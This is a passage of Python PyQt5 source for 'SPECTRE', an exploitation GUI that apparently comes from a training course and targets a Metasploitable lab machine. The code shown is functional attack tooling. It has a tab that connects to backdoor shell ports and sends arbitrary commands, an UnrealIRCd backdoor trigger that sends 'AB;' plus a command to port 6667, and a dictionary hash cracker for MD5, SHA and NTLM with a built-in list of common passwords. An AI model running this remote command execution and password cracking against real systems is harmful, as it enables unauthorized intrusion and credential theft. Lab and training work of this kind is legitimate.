            if obj: b.setObjectName(obj)
            b.clicked.connect(lambda _, v=p: (self.port.setValue(v), self._connect()))
            btn.addWidget(b)
        btn.addStretch(); lay.addLayout(btn)

        cmd_row = QHBoxLayout()
        cmd_row.addWidget(flabel("CMD:"))
        self.cmd = QLineEdit("id && whoami && uname -a"); cmd_row.addWidget(self.cmd)
        run = QPushButton("▶  EXEC"); run.setObjectName("green"); run.clicked.connect(self._exec)
        cmd_row.addWidget(run); lay.addLayout(cmd_row)

        irc_row = QHBoxLayout()
        irc_row.addWidget(flabel("IRC CMD (UnrealIRCd backdoor):"))
        self.irc_cmd = QLineEdit("id"); irc_row.addWidget(self.irc_cmd)
        irc_b = QPushButton("▶  IRC  EXEC"); irc_b.setObjectName("cyan"); irc_b.clicked.connect(self._irc_exec)
        irc_row.addWidget(irc_b); lay.addLayout(irc_row)

        lay.addWidget(hdr("▸  OUTPUT"))
        self.out = Terminal(); lay.addWidget(self.out)
        self._sock = None

    def _connect(self):
        ip   = self.ip.text().strip()
        port = self.port.value()
        self.out.info(f"Connecting to {ip}:{port}...")
        def w():
            try:
                self._sock = socket.socket(); self._sock.settimeout(5)
                self._sock.connect((ip, port))
                self.out.ok(f"✓ Connected to {ip}:{port}")
                try:
                    banner = self._sock.recv(512).decode(errors="replace").strip()
                    if banner: self.out.ok(f"Banner: {banner}")
                except: pass
                self._sock.settimeout(3)
            except Exception as e:
                self.out.err(f"Connection failed: {e}"); self._sock = None
        threading.Thread(target=w, daemon=True).start()

    def _exec(self):
        if not self._sock: self.out.err("Not connected — click a backdoor button first!"); return
        cmd = self.cmd.text().strip()
        def w():
            try:
                self._sock.send((cmd + "\n").encode()); time.sleep(0.8)
                out = b""
                self._sock.settimeout(3)
                while True:
                    try: chunk = self._sock.recv(4096); out += chunk
                    except: break
                    if len(chunk) < 4096: break
                self.out.ok(f"$ {cmd}")
                for line in out.decode(errors="replace").splitlines():
                    self.out.log(f"  {line}", C["text1"])
            except Exception as e: self.out.err(str(e))
        threading.Thread(target=w, daemon=True).start()

    def _irc_exec(self):
        ip  = self.ip.text().strip()
        cmd = self.irc_cmd.text().strip()
        self.out.info(f"UnrealIRCd backdoor: AB;{cmd}")
        def w():
            try:
                s = socket.socket(); s.settimeout(6)
                s.connect((ip, 6667))
                time.sleep(0.5)
                s.send(f"AB;{cmd}\r\n".encode()); time.sleep(1.5)
                out = b""
                try:
                    while True:
                        chunk = s.recv(4096); out += chunk
                        if len(chunk) < 4096: break
                except: pass
                s.close()
                result = out.decode(errors="replace").strip()
                self.out.ok(f"IRC backdoor response:")
                for line in result.splitlines()[:20]: self.out.log(f"  {line}", C["text1"])
            except Exception as e: self.out.err(str(e))
        threading.Thread(target=w, daemon=True).start()


# ════════════════════════════════════════════════════════════════
#  TAB 6 — HASH CRACKER
# ════════════════════════════════════════════════════════════════
import hashlib

BUILTIN_WORDS = [
    "password","123456","admin","root","toor","letmein","qwerty",
    "msfadmin","password1","abc123","monkey","dragon","master",
    "sunshine","welcome","shadow","iloveyou","rockyou","passw0rd",
    "test","guest","default","changeme","111111","654321","123123",
    "user","postgres","kali","linux","hacker","P@ssw0rd","Admin@123",
]

class HashTab(QWidget):
    def __init__(self):
        super().__init__()
        self._worker = None; self._words = BUILTIN_WORDS[:]
        lay = QVBoxLayout(self); lay.setSpacing(10); lay.setContentsMargins(18,16,18,12)
        lay.addWidget(hdr("▸  HASH  CRACKER  —  hashlib  dictionary  attack"))

        how = QLabel(
            "  HOW TO USE:  "
            "① PLAINTEXT → click hash button → hash fills automatically  "
            "② Click CRACK HASH  "
            "③ Or paste a real hash and load rockyou.txt"
        )
        how.setWordWrap(True)
        how.setStyleSheet(f"background:{C['bg2']};color:{C['gold']};font-size:10px;"
                         f"padding:10px;border:1px solid {C['border2']};border-radius:6px;")
        lay.addWidget(how)

        lay.addWidget(hdr("▸  STEP 1 — GENERATE"))
        g = QHBoxLayout(); g.addWidget(flabel("PLAINTEXT:"))
        self.gen = QLineEdit(); self.gen.setPlaceholderText("Type any word here...")
        g.addWidget(self.gen)
        for a in ["MD5","SHA1","SHA256","NTLM"]:
            b = QPushButton(a); b.setObjectName("cyan")
            b.clicked.connect(lambda _, x=a: self._gen(x)); g.addWidget(b)
        lay.addLayout(g)

        lay.addWidget(hdr("▸  STEP 2 — CRACK"))
        cfg = QGridLayout(); cfg.setSpacing(10); cfg.setColumnStretch(1,4)
        cfg.addWidget(flabel("HASH"), 0, 0)
        self.hash_in = QLineEdit(); self.hash_in.setPlaceholderText("Auto-filled when you click a hash button above, or paste here")
        cfg.addWidget(self.hash_in, 0, 1, 1, 3)
        cfg.addWidget(flabel("ALGO"), 1, 0)
        self.algo = QComboBox(); self.algo.addItems(["MD5","SHA1","SHA256","SHA512","NTLM"])
        cfg.addWidget(self.algo, 1, 1)
        self.wl_lbl = QLabel(f"Built-in ({len(BUILTIN_WORDS)} words)")
        self.wl_lbl.setStyleSheet(f"color:{C['gold2']};font-size:10px;padding-left:8px;")
        cfg.addWidget(self.wl_lbl, 1, 2, 1, 2); lay.addLayout(cfg)

        btn = QHBoxLayout()
        wl = QPushButton("📂  LOAD  WORDLIST"); wl.clicked.connect(self._load)
        self.crack_btn = QPushButton("💀  CRACK  HASH"); self.crack_btn.clicked.connect(self._crack)
        stop = QPushButton("■  STOP"); stop.setObjectName("red"); stop.clicked.connect(self._stop)
        btn.addWidget(wl); btn.addWidget(self.crack_btn); btn.addWidget(stop); btn.addStretch()
        lay.addLayout(btn)

        self.prog = QProgressBar(); lay.addWidget(self.prog)
        lay.addWidget(hdr("▸  OUTPUT"))
        self.out = Terminal(); lay.addWidget(self.out)

    def _gen(self, algo):
        word = self.gen.text().strip()
        if not word: self.out.warn("Type a word in PLAINTEXT first!"); return
        b = word.encode()
        if algo=="MD5":    h=hashlib.md5(b).hexdigest()
        elif algo=="SHA1": h=hashlib.sha1(b).hexdigest()
        elif algo=="SHA256":h=hashlib.sha256(b).hexdigest()
        elif algo=="NTLM":
            try: h=hashlib.new("md4",word.encode("utf-16-le")).hexdigest()
            except: h=hashlib.md5(b).hexdigest()
        else: return
        self.hash_in.setText(h)
        self.algo.setCurrentText(algo if algo in ["MD5","SHA1","SHA256"] else "MD5")
        self.out.info(f"  {algo}('{word}') = {h}")
        self.out.warn("  ↑ Hash filled — click  💀 CRACK HASH  now!")

    def _load(self):
        path,_=QFileDialog_open(self)
        if path:
            self._words=open(path,errors="replace").read().splitlines()
            self.wl_lbl.setText(f"{os.path.basename(path)} ({len(self._words):,})")
            self.out.info(f"Loaded: {len(self._words):,} words")

    def _crack(self):
        h=self.hash_in.text().strip()
        if not h: self.out.warn("No hash! Use Step 1 or paste manually."); return
        self.out.clear(); self.prog.setValue(0)
        self.out.info(f"Cracking {self.algo.currentText()}: {h}")
        self.out.info(f"Wordlist: {len(self._words):,} words")
        self._worker=_HashWorker(h, self.algo.currentText(), self._words, self.out, self.prog)
        self._worker.start()

    def _stop(self):
        if self._worker: self._worker._stop=True


def QFileDialog_open(parent):
    from PyQt5.QtWidgets import QFileDialog
    import os
    return QFileDialog.getOpenFileName(parent,"Open Wordlist",
        "/usr/share/wordlists","Text (*.txt);;All (*)")


class _HashWorker(QThread):
    def __init__(self,target,algo,words,out,prog):
        super().__init__()
        self.target=target.lower().strip()
        self.algo=algo; self.words=words
        self.out=out; self.prog=prog; self._stop=False

    def _h(self,w):
        b=w.encode("utf-8",errors="replace")
        if self.algo=="MD5":    return hashlib.md5(b).hexdigest()
        if self.algo=="SHA1":   return hashlib.sha1(b).hexdigest()
        if self.algo=="SHA256": return hashlib.sha256(b).hexdigest()
        if self.algo=="SHA512": return hashlib.sha512(b).hexdigest()
        if self.algo=="NTLM":
            try: return hashlib.new("md4",w.encode("utf-16-le")).hexdigest()
            except: return hashlib.md5(b).hexdigest()
        return hashlib.md5(b).hexdigest()

    def run(self):
        total=len(self.words)
        for i,word in enumerate(self.words):
            if self._stop: self.out.warn("Stopped."); return
            if self._h(word)==self.target:
                self.out.ok(f"  ✓✓✓  CRACKED!  →  '{word}'")
                self.prog.setValue(100); return
            if i%300==0: self.prog.setValue(int(i/total*100))
        self.prog.setValue(100)
        self.out.warn("Not found — load a larger wordlist (rockyou.txt)")


# ════════════════════════════════════════════════════════════════
#  MAIN WINDOW
# ════════════════════════════════════════════════════════════════
import os

class SpectreWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("SPECTRE  ─  Metasploitable Exploitation Framework")
        self.setMinimumSize(1120, 800)
        self.setStyleSheet(QSS)

        root = QWidget(); self.setCentralWidget(root)
        rl = QVBoxLayout(root); rl.setSpacing(0); rl.setContentsMargins(0,0,0,0)

        # ═══ HEADER ═══
        hd = QWidget(); hd.setFixedHeight(72)
        hd.setStyleSheet(
            f"background:qlineargradient(x1:0,y1:0,x2:1,y2:0,"
            f"stop:0 {C['bg0']},stop:0.3 {C['crimson']},stop:0.5 {C['bg1']},"
            f"stop:0.7 {C['crimson']},stop:1 {C['bg0']});"
            f"border-bottom:2px solid {C['gold']};"
        )
        hl = QHBoxLayout(hd); hl.setContentsMargins(22,0,22,0)

        logo = QLabel("☠  SPECTRE")
        logo.setStyleSheet(
            f"color:{C['gold']};font-size:26px;font-weight:bold;"
            f"letter-spacing:10px;font-family:'Consolas',monospace;"
        )
        hl.addWidget(logo)

        sep = QLabel("│")
        sep.setStyleSheet(f"color:{C['border2']};font-size:20px;margin:0 16px;")
        hl.addWidget(sep)

        sub = QLabel("Metasploitable Exploitation Framework  ·  Pure Python  ·  No Root Required")
        sub.setStyleSheet(f"color:{C['text2']};font-size:11px;letter-spacing:2px;")
        hl.addWidget(sub); hl.addStretch()

        target = QLabel("⦿  TARGET: 192.168.108.157")
        target.setStyleSheet(f"color:{C['red']};font-size:11px;font-weight:bold;letter-spacing:1px;")
        hl.addWidget(target)

        for lbl,col in [("■ socket",C["gold"]),("■ requests",C["gold"]),("■ hashlib",C["gold"])]:
            d=QLabel(lbl); d.setStyleSheet(f"color:{col};font-size:9px;letter-spacing:1px;margin-left:16px;")
            hl.addWidget(d)

        rl.addWidget(hd)

        # ═══ TABS ═══
        c=QWidget(); cl=QVBoxLayout(c); cl.setContentsMargins(14,12,14,8)
        tabs=QTabWidget()
        tabs.addTab(ReconTab(),      "🔍  SERVICE  RECON")
        tabs.addTab(FTPBackdoorTab(),"💀  FTP  BACKDOOR")
        tabs.addTab(BruteTab(),      "🔑  BRUTE  FORCE")
        tabs.addTab(WebAttackTab(),  "🌐  WEB  ATTACK")
        tabs.addTab(BackdoorTab(),   "🚪  BACKDOOR  CONNECT")
        tabs.addTab(HashTab(),       "🔓  HASH  CRACKER")
        cl.addWidget(tabs); rl.addWidget(c)

        # ═══ FOOTER ═══
        f=QLabel("  ⚠  FOR AUTHORIZED PENETRATION TESTING & EDUCATIONAL PURPOSES ONLY  ─  John Bryce / ThinkCyber  ·  ZX310")
        f.setAlignment(Qt.AlignCenter)
        f.setStyleSheet(
            f"background:{C['bg0']};color:{C['gold']};font-size:9px;"
            f"letter-spacing:2px;padding:7px;"
            f"border-top:1px solid {C['border2']};"
        )
        rl.addWidget(f)


if __name__ == "__main__":
    app = QApplication(sys.argv)
    app.setApplicationName("SPECTRE")
    win = SpectreWindow()
    win.show()
    sys.exit(app.exec_())
